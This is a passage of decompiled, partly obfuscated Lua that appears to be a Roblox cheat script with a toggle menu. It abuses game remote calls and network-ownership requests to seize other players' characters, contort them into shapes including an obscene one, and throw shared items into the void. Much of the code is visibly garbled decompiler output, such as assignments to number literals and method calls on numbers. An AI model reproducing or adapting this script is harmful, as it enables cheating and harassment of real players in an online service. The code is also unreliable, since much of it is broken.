                        instrumentHeldObjects[r424] = tick();
                        instrumentFailedObjects[r424] = nil;
                        
                        return true;
                    end;
                    
                    return false; 
                end;
                
                dropInstrumentToVoid = function(arg1_308, ...)
                    r427 = arg1_308;
                    
                    if not r427 or not r427.Parent then
                        instrumentHeldObjects[r427] = nil;
                        
                        return;
                    end;
                    
                    d = r427;
                    
                    e = d.FindFirstChild(d, "HoldPart");
                    
                    if not e then
                        instrumentHeldObjects[r427] = nil;
                        
                        return;
                    end;
                    
                    r428 = CFrame.new(0, -500, 0);
                    r429 = e.FindFirstChild(e, "DropItemRemoteFunction");
                    
                    if r429 then
                        pcall(function(...)
                            v2 = "Vector3";
                            d = r429;
                            
                            d.InvokeServer(d, r427, r428, Env[v2].new(0, 97.69, 0));
                            
                            return; 
                        end);
                    end;
                    
                    instrumentHeldObjects[r427] = nil;
                    
                    return; 
                end;
                instrumentLastTick = 0;
                instrumentLastCleanup = 0;
                instrumentAuraLoop = function(...)
                    while instrumentAuraActive do
                        
                        h = tick();
                        d = h - instrumentLastTick < .4;
                        
                        if d then
                            d = r25.Heartbeat;
                            
                            d.Wait(d);
                        end;
                        
                        instrumentLastTick = h;
                        
                        if h - instrumentLastCleanup > 3 then
                            for j, P in ("instrumentHeldObjects")[1], pairs(instrumentHeldObjects) do
                                d = h;
                                
                                if not j or not j.Parent then
                                    instrumentHeldObjects[j] = nil;
                                end; 
                            end;
                            
                            for j, P in ("instrumentFailedObjects")[1], pairs(instrumentFailedObjects) do
                                X = not j;
                                
                                H = tick();
                                
                                if X then
                                    d = H;
                                    
                                    if X then
                                        instrumentFailedObjects[j] = nil;
                                    end;
                                else
                                    g = not j.Parent or h - P > 10;
                                    d = d;
                                end; 
                            end;
                            
                            instrumentLastCleanup = h;
                        end;
                        
                        R = P[3];
                        
                        for R, P in P[1], ipairs(smartFindInstruments()) do
                            v9 = R;
                            N = 0 >= 10;
                            X = h;
                            
                            if N then
                                d = X;
                                
                                if N then
                                    
                                else
                                    0 = 0 + 1;
                                    
                                    N = P.Parent and not instrumentHeldObjects[P];
                                    d = P.Parent and not instrumentHeldObjects[P];
                                    
                                    if P.Parent and not instrumentHeldObjects[P] then
                                        if r423(P) then
                                            0 = 0 + 1;
                                        end;
                                    end;
                                end;
                            else
                                H = 0 >= 20;
                            end; 
                        end;
                        
                        P = instrumentHeldObjects;
                        
                        for R, P in pairs(P) do
                            if 0 >= 5 then
                                
                            else
                                d = d;
                                
                                if R.Parent and h - P >= 2.7 then
                                    dropInstrumentToVoid(R);
                                    
                                    0 = 0 + 1;
                                else
                                    if not R.Parent then
                                        instrumentHeldObjects[R] = nil;
                                    end;
                                end;
                            end; 
                        end;
                        
                        v9 = r25.Heartbeat;
                        
                        v9.Wait(v9); 
                    end;
                    
                    return; 
                end;
                vm304 = FunTab;
                
                vm304.CreateToggle(vm304, {
                    ["Name"] = "Use all Instruments    <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">FAST</font>    <font face=\"GothamBlack\" color=\"rgb(0,255,0)\">INSTRUMENT</font>  <font face=\"GothamBlack\" color=\"rgb(39,245,218)\">PREMIUM</font>",
                    ["CurrentValue"] = false,
                    ["Callback"] = function(arg1_309, ...)
                        h = arg1_309;
                        instrumentAuraActive = h;
                        
                        if not h then
                            instrumentHeldObjects = {};
                            instrumentFailedObjects = {};
                        else
                            instrumentHeldObjects = {};
                            instrumentFailedObjects = {};
                            instrumentLastTick = 0;
                            instrumentLastCleanup = 0;
                            
                            task.spawn(instrumentAuraLoop);
                        end;
                        
                        return; 
                    end
                });
                
                player = r222.LocalPlayer;
                activeForm = nil;
                formEnabled = false;
                copyMovementEnabled = false;
                currentPreset = "Penis Head";
                scriptRagdollToy = nil;
                ragdollMonitor = nil;
                RAGDOLL_UNIQUE_ID = nil;
                isRespawning = false;
                formDistance = 10;
                formOrientation = 0;
                formPresets = {
                    ["Penis Head"] = {
                        ["Torso"] = {
                            ["pos"] = Vector3.new(0, -10, 0),
                            ["rot"] = CFrame.Angles(0, 0, 0)
                        },
                        ["Right Arm"] = {
                            ["pos"] = Vector3.new(0, 3, 0),
                            ["rot"] = CFrame.Angles(0, 0, math.rad(90))
                        },
                        ["Left Arm"] = {
                            ["pos"] = Vector3.new(0, 0, 0),
                            ["rot"] = CFrame.Angles(0, 0, math.rad(-90))
                        },
                        ["Right Leg"] = {
                            ["pos"] = Vector3.new(1.75, 0, 0),
                            ["rot"] = CFrame.Angles(0, 0, 0)
                        },
                        ["Left Leg"] = {
                            ["pos"] = Vector3.new(-1, 0, 0),
                            ["rot"] = CFrame.Angles(0, 0, 0)
                        },
                        ["Head"] = {
                            ["pos"] = Vector3.new(0, 4, 0),
                            ["rot"] = CFrame.Angles(0, math.rad(180), 0)
                        }
                    },
                    ["L Shape"] = {
                        ["Torso"] = {
                            ["pos"] = Vector3.new(0, -10, 0),
                            ["rot"] = CFrame.Angles(0, 0, 0)
                        },
                        ["Right Arm"] = {
                            ["pos"] = Vector3.new(0, 3, 0),
                            ["rot"] = CFrame.Angles(0, 0, math.rad(90))
                        },
                        ["Left Arm"] = {
                            ["pos"] = Vector3.new(0, 0, 0),
                            ["rot"] = CFrame.Angles(0, 0, math.rad(-90))
                        },
                        ["Right Leg"] = {
                            ["pos"] = Vector3.new(0, -10, 0),
                            ["rot"] = CFrame.Angles(0, 0, 0)
                        },
                        ["Left Leg"] = {
                            ["pos"] = Vector3.new(-1, 0, 0),
                            ["rot"] = CFrame.Angles(0, 0, 0)
                        },
                        ["Head"] = {
                            ["pos"] = Vector3.new(0, -10, 0),
                            ["rot"] = CFrame.Angles(0, 0, 0)
                        }
                    },
                    ["Ice Cream"] = {
                        ["Torso"] = {
                            ["pos"] = Vector3.new(0, 0, 0),
                            ["rot"] = CFrame.Angles(0, 0, 0)
                        },
                        ["Right Arm"] = {
                            ["pos"] = Vector3.new(0, -1, 0),
                            ["rot"] = CFrame.Angles(0, 0, math.rad(90))
                        },
                        ["Left Arm"] = {
                            ["pos"] = Vector3.new(0, -1, 0),
                            ["rot"] = CFrame.Angles(0, 0, math.rad(90))
                        },
                        ["Right Leg"] = {
                            ["pos"] = Vector3.new(0, -1, 0),
                            ["rot"] = CFrame.Angles(0, 0, math.rad(90))
                        },
                        ["Left Leg"] = {
                            ["pos"] = Vector3.new(0, -1, 0),
                            ["rot"] = CFrame.Angles(0, 0, math.rad(90))
                        },
                        ["Head"] = {
                            ["pos"] = Vector3.new(0, 1.5, 0),
                            ["rot"] = CFrame.Angles(0, 0, 0)
                        }
                    },
                    ["Dog"] = {
                        ["Torso"] = {
                            ["pos"] = Vector3.new(0, -1, 0),
                            ["rot"] = CFrame.Angles(math.rad(270), math.rad(0), math.rad(0))
                        },
                        ["Right Arm"] = {
                            ["pos"] = Vector3.new(-1, -2.5, 1),
                            ["rot"] = CFrame.Angles(math.rad(180), math.rad(0), math.rad(90))
                        },
                        ["Left Arm"] = {
                            ["pos"] = Vector3.new(1, -2.5, 1),
                            ["rot"] = CFrame.Angles(math.rad(180), math.rad(0), math.rad(90))
                        },
                        ["Right Leg"] = {
                            ["pos"] = Vector3.new(1, -2, -1),
                            ["rot"] = CFrame.Angles(math.rad(0), math.rad(0), math.rad(90))
                        },
                        ["Left Leg"] = {
                            ["pos"] = Vector3.new(-1, -2, -1),
                            ["rot"] = CFrame.Angles(math.rad(0), math.rad(0), math.rad(90))
                        },
                        ["Head"] = {
                            ["pos"] = Vector3.new(0, 0, -1),
                            ["rot"] = CFrame.Angles(math.rad(0), math.rad(0), math.rad(0))
                        }
                    },
                    ["Square"] = {
                        ["Torso"] = {
                            ["pos"] = Vector3.new(0, 0, 0),
                            ["rot"] = CFrame.Angles(math.rad(0), math.rad(0), math.rad(0))
                        },
                        ["Right Arm"] = {
                            ["pos"] = Vector3.new(0.5, 0, 0),
                            ["rot"] = CFrame.Angles(math.rad(0), math.rad(0), math.rad(0))
                        },
                        ["Left Arm"] = {
                            ["pos"] = Vector3.new(0.5, 0, 0),
                            ["rot"] = CFrame.Angles(math.rad(0), math.rad(0), math.rad(0))
                        },
                        ["Right Leg"] = {
                            ["pos"] = Vector3.new(0.5, 0, 0),
                            ["rot"] = CFrame.Angles(math.rad(0), math.rad(0), math.rad(0))
                        },
                        ["Left Leg"] = {
                            ["pos"] = Vector3.new(0.5, 0, 0),
                            ["rot"] = CFrame.Angles(math.rad(0), math.rad(0), math.rad(0))
                        },
                        ["Head"] = {
                            ["pos"] = Vector3.new(0, 0, 0),
                            ["rot"] = CFrame.Angles(math.rad(0), math.rad(0), math.rad(0))
                        }
                    }
                };
                toy_spawn = function(arg1_310, arg2_310, arg3_310, ...)
                    v2 = vm208;
                    r430 = arg1_310;
                    r431 = arg3_310;
                    e = arg2_310;
                    v4 = vm208;
                    j = typeof(r431) == "string";
                    d = vm208;
                    u = j and string.lower(r431) == "headup" and CFrame.new(e.Position + Vector3.new(0, 1, 0), e.Position) * CFrame.Angles(math.pi, 0, 0);
                    d = v2;
                    g = u;
                    
                    if u then
                        r432 = g;
                        
                        task.spawn(function(...)
                            d = SpawnToyRF;
                            v2 = typeof(r431) == "Vector3" and r431;
                            d = d;
                            d = d;
                            
                            d.InvokeServer(d, r430, r432, v2 or Vector3.zero);
                            
                            return; 
                        end);
                        
                        v2 = tick();
                        d = BackPack.ChildAdded;
                        
                        v4 = d.Connect(d, function(arg1_311, ...)
                            h = arg1_311;
                            v4 = 10128334770796;
                            d = h[r16[r15("\x9fF\t\xa0", v4)]] == r430;
                            
                            if d then
                                d = arg1_311;
                                r433 = d;
                            end;
                            
                            return; 
                        end);
                        j = r433;
                        g = j;
                        
                        if j then
                            task.wait();
                            
                            if r433 or tick() - v2 > 5 then
                                v4.Disconnect(v4);
                                
                                return r433;
                            end;
                        else
                            g = tick() - v2 > 5;
                        end;
                    else
                        g = arg2_310;
                    end; 
                end;
                UpdateRagdollPalletMenu = function(...)
                    task.spawn(function(...)
                        d = player;
                        h = "PlayerGui";
                        
                        h = d.FindFirstChild(d, h);
                        
                        if not h then
                            return;
                        end;
                        
                        e = h.FindFirstChild(h, "MenuGui");
                        
                        if not e or (not scriptRagdollToy or not 12295854200413.FindFirstChild(12295854200413, "ScriptRagdollID")) then
                            return;
                        end;
                        
                        v1 = e.Menu.TabContents.ToyDestroy.Contents;
                        v2 = {};
                        j = BackPack;
                        v9 = j[2];
                        j = j[1];
                        
                        for v4, P in ipairs(j.GetChildren(j)) do
                            R = v4;
                            
                            if P.Name == "RagdollPallet" or P.Name == "PalletLightBrown" then
                                table.insert(v2, P);
                            end; 
                        end;
                        
                        j = P[2];
                        v4 = P[1];
                        
                        for R, H in ipairs(v2) do
                            P = R;
                            
                            if H.FindFirstChild(H, "ScriptRagdollID") and H.ScriptRagdollID.Value == scriptRagdollToy.ScriptRagdollID.Value then
                                v9 = R;
                            else
                                
                            end; 
                        end;
                        
                        if 0 == 0 then
                            return;
                        end;
                        
                        v4 = 0;
                        N = v1.GetChildren;
                        X = {
                            N(v1)
                        };
                        R = N[1];
                        P = N[2];
                        
                        for H, X in ipairs(k(X)) do
                            j = H;
                            d = ipairs;
                            
                            if X.Name == "PalletLightBrown" and X.FindFirstChild(X, "ViewItemButton") then
                                v15 = 0 + 1 == 0;
                                
                                if v15 then
                                    v15 = X.ViewItemButton;
                                    
                                    v15.Text = "Ragdoll Controller (DO NOT DELETE)";
                                    v15.TextScaled = true;
                                    
                                    if v15.FindFirstChild(v15, "LowResImage") then
                                        v15.LowResImage.Image = "";
                                        
                                        break;
                                    end;
                                    
                                    return;
                                else
                                end;
                            end; 
                        end;
                        
                        return; 
                    end);
                    
                    return; 
                end;
                
                local function r434(...)
                    if not formEnabled or (scriptRagdollToy or isRespawning) then
                        return;
                    end;
                    
                    isRespawning = true;
                    g = v6;
                    
                    h = g.GenerateGUID(g, false);
                    
                    for e = 1, 5 do
                        v9 = e;
                        j = player.Character;
                        
                        if j then
                            j = player.Character;
                            
                            g = j.FindFirstChild(j, "Head");
                        end;
                        
                        d = true;
                        
                        if not j then
                            isRespawning = false;
                            
                            return;
                        else
                            P = "PalletLightBrown";
                            
                            R = toy_spawn(P, v4, "headup");
                            
                            if R then
                                
                                P = Instance.new("StringValue");
                                
                                P.Name = "ScriptRagdollID";
                                H = g.GenerateGUID(g, false);
                                
                                P.Value = H;
                                
                                H = R;
                                
                                P.Parent = H;
                                R.Name = "RagdollPallet";
                                
                                N = r15;
                                X = 5;
                                r435 = R.WaitForChild(R, "SoundPart", X);
                                
                                if r435 then
                                    task.spawn(function(...)
                                        e = "formEnabled";
                                        h = Env[e];
                                        g = r435 and r435.Parent;
                                        
                                        while not h do
                                            if g then
                                                e = r435;
                                                
                                                if not e.FindFirstChild(e, "PartOwner") or r435.PartOwner.Value ~= player.Name then
                                                    d = SetNetworkOwner;
                                                    
                                                    d.FireServer(d, r435, r435.CFrame);
                                                end;
                                                
                                                task.wait(.05);
                                            end;
                                            
                                            return; 
                                        end;
                                        
                                        g = r435 and r435.Parent;
                                        d = true; 
                                    end);
                                    X = Instance.new("BodyVelocity", r435);
                                    X.MaxForce = Vector3.new(0, math.huge, 0);
                                    X.Velocity = Vector3.new(0, 1000, 0);
                                    
                                    b = R.GetChildren;
                                    t = {
                                        b(R)
                                    };
                                    v15 = b[2];
                                    v12 = b[3];
                                    
                                    for v12, t in pairs(k(t)) do
                                        j = v12;
                                        
                                        if t.IsA(t, "BasePart") then
                                            t.Transparency = 1;
                                            
                                            t.Size = Vector3.new(0.5, 0.5, 0.5);
                                            t.CanCollide = false;
                                        end; 
                                    end;
                                    
                                    j = r435;
                                    
                                    if j.FindFirstChild(j, "Wood") then
                                        j = r435.Wood;
                                        
                                        j.Destroy(j);
                                    end;
                                    
                                    scriptRagdollToy = R;
                                    
                                    N = g.GenerateGUID(g, false);
                                    RAGDOLL_UNIQUE_ID = N;
                                    isRespawning = false;
                                    
                                    UpdateRagdollPalletMenu();
                                    
                                    return;
                                else
                                    
                                end;
                            end;
                            
                            task.wait(.3);
                        end; 
                    end;
                    
                    isRespawning = false;
                    
                    return; 
                end;
                
                DestroyRagdoll = function(...)
                    if scriptRagdollToy and scriptRagdollToy.Parent then
                        pcall(function(...)
                            d = DestroyToyRF;
                            h = scriptRagdollToy;
                            
                            d.FireServer(d, h);
                            
                            return; 
                        end);
                        
                        task.wait(.1);
                    end;
                    
                    scriptRagdollToy = nil;
                    
                    return; 
                end;
                StartRagdollMonitor = function(...)
                    if ragdollMonitor then
                        task.cancel(ragdollMonitor);
                    end;
                    
                    ragdollMonitor = task.spawn(function(...)
                        while formEnabled do
                            h = "task";
                            
                            Env[h].wait(1);
                            
                            if not scriptRagdollToy or (not scriptRagdollToy.Parent or (not 29024603649227.FindFirstChild(29024603649227, "ScriptRagdollID") or scriptRagdollToy.ScriptRagdollID.Value ~= RAGDOLL_UNIQUE_ID)) then
                                scriptRagdollToy = nil;
                                
                                r434();
                            end; 
                        end;
                        
                        return; 
                    end);
                    
                    return; 
                end;
                vm293 = BackPack.ChildAdded;
                
                vm293.Connect(vm293, function(arg1_312, ...)
                    h = arg1_312;
                    
                    if not formEnabled then
                        return;
                    end;
                    
                    d = task.wait;
                    
                    d(.05);
                    
                    if h.FindFirstChild(h, "ScriptRagdollID") and (h.ScriptRagdollID.Value == RAGDOLL_UNIQUE_ID and h.Parent) then
                        d = arg1_312;
                        scriptRagdollToy = d;
                        
                        UpdateRagdollPalletMenu();
                    end;
                    
                    return; 
                end);
                
                vm293 = BackPack.ChildRemoved;
                
                vm293.Connect(vm293, function(arg1_313, ...)
                    if formEnabled and arg1_313 == scriptRagdollToy then
                        scriptRagdollToy = nil;
                        
                        task.wait(0.5);
                        
                        if formEnabled and not scriptRagdollToy then
                            r434();
                        end;
                    end;
                    
                    return; 
                end);
                
                GetGrabbedCharacter = function(...)
                    d = workspace;
                    
                    h = d.FindFirstChild(d, "GrabParts");
                    
                    if not h then
                        return nil;
                    end;
                    
                    e = h.FindFirstChild(h, "GrabPart");
                    
                    if not e then
                        return nil;
                    end;
                    
                    v1 = e.FindFirstChildOfClass(e, "WeldConstraint") or e.FindFirstChild(e, "Weld");
                    
                    if v1 then
                        v9 = v1.Part1;
                        
                        if v9 then
                            v9 = v1.Part1;
                            
                            u = v9.FindFirstAncestorOfClass(v9, "Model");
                        end;
                        
                        d = not e;
                        g = v9;
                    end;
                    
                    return v1; 
                end;
                RestoreCollisions = function(arg1_314, ...)
                    h = arg1_314;
                    
                    if not h then
                        return;
                    end;
                    
                    if h.torso and h.torso.Parent then
                    end; 
                end;
                ApplyNoclipToForm = function(arg1_315, ...)
                    h = arg1_315;
                    
                    if h.torso and h.torso.Parent then
                        h.torso.CanCollide = false;
                    end;
                    
                    if h.head and h.head.Parent then
                        h.head.CanCollide = false;
                    end;
                    
                    if h.hrp and h.hrp.Parent then
                        h.hrp.CanCollide = false;
                    end;
                    
                    v2 = "limbs";
                    u = h[v2];
                    v1 = v2[3];
                    u = v2[1];
                    
                    for v1, v9 in u, ipairs(u) do
                        v2 = v1;
                        
                        if v9.part and v9.part.Parent then
                            v9.part.CanCollide = false;
                        end; 
                    end;
                    
                    return; 
                end;
                GetCharacterParts = function(arg1_316, ...)
                    h = arg1_316;
                    
                    if not h then
                        return nil;
                    end;
                    
                    e = h.FindFirstChild(h, "Torso");
                    
                    if not e then
                        return nil;
                    end;
                    
                    v1 = {};
                    v4 = "Left Arm";
                    R = "Left Leg";
                    v2 = v4[3];
                    u = v4[2];
                    
                    for v2, j in ipairs(g) do
                        v4 = v2;
                        
                        R = h.FindFirstChild(h, j);
                        
                        if R then
                            
                            P = R.FindFirstChild(R, "RagdollLimbPart");
                            
                            if P then
                                
                                H = P.IsA(P, "BasePart");
                            end;
                            
                            if P then
                                table.insert(v1, {
                                    ["part"] = P,
                                    ["name"] = j
                                });
                            end;
                        end; 
                    end;
                    
                    return {
                        ["torso"] = e,
                        ["head"] = h.FindFirstChild(h, "Head"),
                        ["hrp"] = h.FindFirstChild(h, "HumanoidRootPart"),
                        ["limbs"] = v1
                    }; 
                end;
                
                local function r436(...)
                    h = player.Character;
                    
                    if not h then
                        return;
                    end;
                    
                    e = h.FindFirstChild(h, "Torso") or (h.FindFirstChild(h, "UpperTorso") or h.FindFirstChild(h, "HumanoidRootPart"));
                    
                    if not e then
                        return;
                    end;
                    
                    v1 = activeForm.parts;
                    
                    if v1.hrp and v1.hrp.Parent then
                        
                        v1.hrp.CFrame = CFrame.new(0, 0, 0);
                        v1.hrp.AssemblyLinearVelocity = Vector3.zero;
                        v1.hrp.AssemblyAngularVelocity = Vector3.zero;
                    end;
                    
                    u = Vector3.new(e.CFrame.LookVector.X, 0, e.CFrame.LookVector.Z).Unit;
                    v9 = Vector3.new(e.Position.X, e.Position.Y, e.Position.Z) + u * formDistance;
                    v4 = CFrame.new(v9, v9 + u) * CFrame.Angles(0, math.rad(formOrientation), 0);
                    
                    ApplyNoclipToForm(v1);
                    
                    v1.torso.AssemblyLinearVelocity = Vector3.zero;
                    v1.torso.AssemblyAngularVelocity = Vector3.zero;
                    v1.torso.Anchored = false;
                    
                    d = v1.torso;
                    j = CFrame.new(v9, v9 + u) * CFrame.Angles(0, math.rad(formOrientation), 0);
                    
                    d.CFrame = j;
                    
                    if v1.head and v1.head.Parent then
                        
                        P = r15("p9iA", 21632134539097);
                        
                        j = h.FindFirstChild(h, r16[P]);
                        
                        if j then
                            v1.head.AssemblyLinearVelocity = Vector3.zero;
                            v1.head.AssemblyAngularVelocity = Vector3.zero;
                            v1.head.Anchored = false;
                            
                            P = e.CFrame;
                            
                            v1.head.CFrame = v4 * P.ToObjectSpace(P, j.CFrame);
                        end;
                    end;
                    
                    d = d;
                    d = d;
                    N = d;
                    d = N;
                    limbMap = {
                        ["Left Arm"] = h.FindFirstChild(h, "Left Arm") or h.FindFirstChild(h, "LeftUpperArm"),
                        ["Right Arm"] = h.FindFirstChild(h, "Right Arm") or h.FindFirstChild(h, "RightUpperArm"),
                        ["Left Leg"] = h.FindFirstChild(h, "Left Leg") or h.FindFirstChild(h, "LeftUpperLeg"),
                        ["Right Leg"] = h.FindFirstChild(h, "Right Leg") or h.FindFirstChild(h, "RightUpperLeg")
                    };
                    X = "limbs";
                    R = X[2];
                    j = X[1];
                    
                    for P, X in ipairs(v1[X]) do
                        H = P;
                        d = {
                            ["Left Arm"] = h.FindFirstChild(h, "Left Arm") or h.FindFirstChild(h, "LeftUpperArm"),
                            ["Right Arm"] = h.FindFirstChild(h, "Right Arm") or h.FindFirstChild(h, "RightUpperArm"),
                            ["Left Leg"] = h.FindFirstChild(h, "Left Leg") or h.FindFirstChild(h, "LeftUpperLeg"),
                            ["Right Leg"] = h.FindFirstChild(h, f[Y]) or h.FindFirstChild(h, "RightUpperLeg")
                        };
                        
                        if X.part and X.part.Parent then
                            X.part.AssemblyLinearVelocity = Vector3.zero;
                            X.part.AssemblyAngularVelocity = Vector3.zero;
                            X.part.Anchored = false;
                            
                            g = e.CFrame;
                            
                            X.part.CFrame = v4 * g.ToObjectSpace(g, limbMap[X.name].CFrame) * CFrame.Angles(0, math.rad(90), math.rad(270)) * CFrame.new(.4, 0, 0);
                        end; 
                    end;
                    
                    return; 
                end;
                
                ApplyForm = function(...)
                    if not activeForm or not formEnabled then
                        return;
                    end;
                    
                    h = activeForm.char;
                    
                    d = h.FindFirstChild(h, "Head");
                    e = ipairs;
                    
                    if not e or not d.FindFirstChild(d, "PartOwner") then
                        return;
                    end;
                    
                    if copyMovementEnabled then
                        r436();
                        
                        return;
                    end;
                    
                    v1 = activeForm.parts;
                    u = player.Character;
                    
                    if not u then
                        return;
                    end;
                    
                    v2 = u.FindFirstChild(u, "Torso") or u.FindFirstChild(u, "HumanoidRootPart");
                    
                    if not v2 or (not v1.torso or not v1.torso.Parent) then
                        return;
                    end;
                    
                    if v1.hrp and v1.hrp.Parent then
                        
                        v1.hrp.CFrame = CFrame.new(0, 0, 0);
                        v1.hrp.AssemblyLinearVelocity = Vector3.zero;
                        v1.hrp.AssemblyAngularVelocity = Vector3.zero;
                    end;
                    
                    v9 = Vector3.new(v2.CFrame.LookVector.X, 0, v2.CFrame.LookVector.Z).Unit;
                    j = Vector3.new(v2.Position.X, v2.Position.Y, v2.Position.Z) + v9 * formDistance;
                    R = CFrame.new(j, j + v9) * CFrame.Angles(0, math.rad(formOrientation), 0);
                    P = formPresets[currentPreset];
                    
                    ApplyNoclipToForm(v1);
                    
                    v1.torso.AssemblyLinearVelocity = Vector3.zero;
                    v1.torso.AssemblyAngularVelocity = Vector3.zero;
                    v1.torso.Anchored = false;
                    v1.torso.CFrame = R * CFrame.new(P.Torso.pos) * P.Torso.rot;
                    
                    if v1.head and v1.head.Parent then
                        v1.head.AssemblyLinearVelocity = Vector3.zero;
                        v1.head.AssemblyAngularVelocity = Vector3.zero;
                        v1.head.Anchored = false;
                        v1.head.CFrame = R * CFrame.new(P.Head.pos) * P.Head.rot;
                    end;
                    
                    v15 = {
                        ipairs(v1.limbs)
                    };
                    H = v15[2];
                    X = v15[3];
                    
                    N = ipairs(v1.limbs);
                    v4 = P;
                    
                    while not H do
                        repeat
                            
                        until j(R, P); 
                    end;
                    
                    H.Destroy(H); 
                end;
                SetupForm = function(arg1_317, ...)
                    r437 = arg1_317;
                    
                    if not formEnabled then
                        return;
                    end;
                    
                    d = r437;
                    
                    r438 = d.FindFirstChildOfClass(d, "Humanoid");
                    
                    if not r438 then
                        return;
                    end;
                    
                    task.wait(.3);
                    
                    v1 = GetCharacterParts(r437);
                    
                    if not v1 then
                        return;
                    end;
                    
                    activeForm = {
                        ["char"] = r437,
                        ["parts"] = v1,
                        ["isGrabbed"] = true,
                        ["connection"] = nil
                    };
                    
                    task.spawn(function(...)
                        h = activeForm;
                        g = v2.char == r437 and (r437.Parent and formEnabled);
                        
                        while not h do
                            if g then
                                v2 = "~\n\x00\x04";
                                d = r437;
                                e = r438;
                                
                                h = d.FindFirstChild(d, r16[r15(v2, 31138935060644)]);
                                
                                if h then
                                    d = r437;
                                    g = h.FindFirstChild(h, "PartOwner") and h.PartOwner.Value == player.Name;
                                end;
                                
                                d = e;
                                
                                if not h then
                                    e = player.Character;
                                    e = e and e.FindFirstChild(e, "HumanoidRootPart");
                                    
                                    if h then
                                        g = e and (e.Position - h.Position).Magnitude <= 60;
                                        d = not g;
                                    end;
                                    
                                    if h then
                                        d = SetNetworkOwner;
                                        
                                        d.FireServer(d, h, h.CFrame);
                                    end;
                                end;
                                
                                d = r438;
                                
                                e = d.FindFirstChild(d, "Ragdolled");
                                
                                if e then
                                    d = r438;
                                    g = not e.Value and scriptRagdollToy;
                                end;
                                
                                if e then
                                    d = scriptRagdollToy;
                                    
                                    v1 = d.FindFirstChild(d, "SoundPart");
                                    
                                    if v1 then
                                        
                                        g = d.FindFirstChild(d, r16[r15(v2, 31138935060644)]);
                                    end;
                                    
                                    if v1 then
                                        firetouchinterest(v1, h, 0);
                                        
                                        task.wait();
                                        
                                        firetouchinterest(v1, h, 1);
                                    end;
                                end;
                                
                                task.wait(.1);
                            end;
                            
                            return; 
                        end;
                        
                        v2 = activeForm;
                        g = v2.char == r437 and (r437.Parent and formEnabled);
                        d = d; 
                    end);
                    
                    v2 = r25.Heartbeat;
                    activeForm.connection = v2.Connect(v2, function(...)
                        if not formEnabled then
                            return;
                        end;
                        
                        activeForm.isGrabbed = GetGrabbedCharacter() == r437;
                        
                        ApplyForm();
                        
                        return; 
                    end);
                    
                    return; 
                end;
                StopCurrentForm = function(...)
                    if activeForm then
                        if activeForm.parts then
                            RestoreCollisions(activeForm.parts);
                        end;
                        
                        d = activeForm.connection;
                        
                        if d then
                            d = activeForm.connection;
                            
                            d.Disconnect(d);
                        end;
                    end;
                    
                    activeForm = nil;
                    
                    return; 
                end;
                vm323 = FormTab;
                
                vm323.CreateLabel(vm323, "Form Grab", "Hand");
                
                vm323 = FormTab;
                
                vm323.CreateToggle(vm323, {
                    ["Name"] = "Enable Form Grab   <font face=\"GothamBlack\" color=\"rgb(240,184,111)\">PALLET</font>   <font face=\"GothamBlack\" color=\"rgb(0,140,255)\">RAGDOLL</font>",
                    ["CurrentValue"] = false,
                    ["Flag"] = "FormGrabToggle",
                    ["Callback"] = function(arg1_318, ...)
                        h = arg1_318;
                        formEnabled = h;
                        
                        if h then
                            r434();
                            
                            StartRagdollMonitor();
                        else
                            StopCurrentForm();
                            
                            DestroyRagdoll();
                            
                            if ragdollMonitor then
                                task.cancel(ragdollMonitor);
                                
                                ragdollMonitor = nil;
                            end;
                            
                            return;
                        end; 
                    end
                });
                
                vm323 = FormTab;
                
                vm323.CreateSlider(vm323, {
                    ["Name"] = "Distance   <font face=\"GothamBlack\" color=\"rgb(0,184,111)\">STUDS</font>",
                    ["Range"] = {
                        0,
                        20
                    },
                    ["Increment"] = 1,
                    ["CurrentValue"] = 10,
                    ["Flag"] = "FormDistance",
                    ["Callback"] = function(arg1_319, ...)
                        formDistance = arg1_319;
                        
                        return; 
                    end
                });
                
                vm323 = FormTab;
                
                vm323.CreateSlider(vm323, {
                    ["Name"] = "Orientation\t  <font face=\"GothamBlack\" color=\"rgb(0,255,15)\">ROTATION</font>",
                    ["Range"] = {
                        0,
                        360
                    },
                    ["Increment"] = 5,
                    ["CurrentValue"] = 0,
                    ["Flag"] = "FormOrientation",
                    ["Callback"] = function(arg1_320, ...)
                        formOrientation = arg1_320;
                        
                        return; 
                    end
                });
                
                vm323 = FormTab;
                
                vm323.CreateDropdown(vm323, {
                    ["Name"] = "Form   <font face=\"GothamBlack\" color=\"rgb(0,59,255)\">DROPTOWN</font>",
                    ["Options"] = {
                        "Penis Head",
                        "L Shape",
                        "Ice Cream",
                        "Dog",
                        "Square"
                    },
                    ["CurrentOption"] = {
                        "Penis Head"
                    },
                    ["Flag"] = "FormPreset",
                    ["Callback"] = function(arg1_321, ...)
                        if copyMovementEnabled then
                            return;
                        end;
                        
                        currentPreset = arg1_321[1];
                        
                        return; 
                    end
                });
                
                vm323 = FormTab;
                
                vm323.CreateToggle(vm323, {
                    ["Name"] = "Copy Movement\t<font face=\"GothamBlack\" color=\"rgb(240,140,0)\">TUFF</font>\t  <font face=\"GothamBlack\" color=\"rgb(39,245,218)\">PREMIUM</font>",
                    ["CurrentValue"] = false,
                    ["Flag"] = "CopyMovement",
                    ["Callback"] = function(arg1_322, ...)
                        copyMovementEnabled = arg1_322;
                        
                        return; 
                    end
                });
                
                vm323 = FormTab;
                
                vm323.CreateButton(vm323, {
                    ["Name"] = "Drop Current Target\t  <font face=\"GothamBlack\" color=\"rgb(255,5,8)\">STOP</font>",
                    ["Callback"] = function(...)
                        StopCurrentForm();
                        
                        return; 
                    end
                });
                
                vm323 = FormTab;
                
                vm323.CreateParagraph(vm323, {
                    ["Title"] = "NOTE",
                    ["Content"] = "DO   <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">NOT ENABLE</font>   Form Grab in House.  Form Grab Work on <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">NPC</font> and <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">PLAYER</font>"
                });
                
                coroutine.wrap(function(...)
                    while task.wait(.1) do
                        if formEnabled then
                            pcall(function(...)
                                d = GetGrabbedCharacter;
                                
                                h = d();
                                
                                if h then
                                    g = not activeForm;
                                end;
                                
                                if h then
                                    SetupForm(h);
                                end;
                                
                                if activeForm and not activeForm.char then
                                    d = r34;
                                    
                                    d.Notify(d, {
                                        ["Title"] = "ERROR",
                                        ["Image"] = "x",
                                        ["Content"] = "Target Lost",
                                        ["Duration"] = 3
                                    });
                                    
                                    StopCurrentForm();
                                    
                                    return;
                                end;
                                
                                if activeForm and activeForm.char then
                                    e = player.Character;
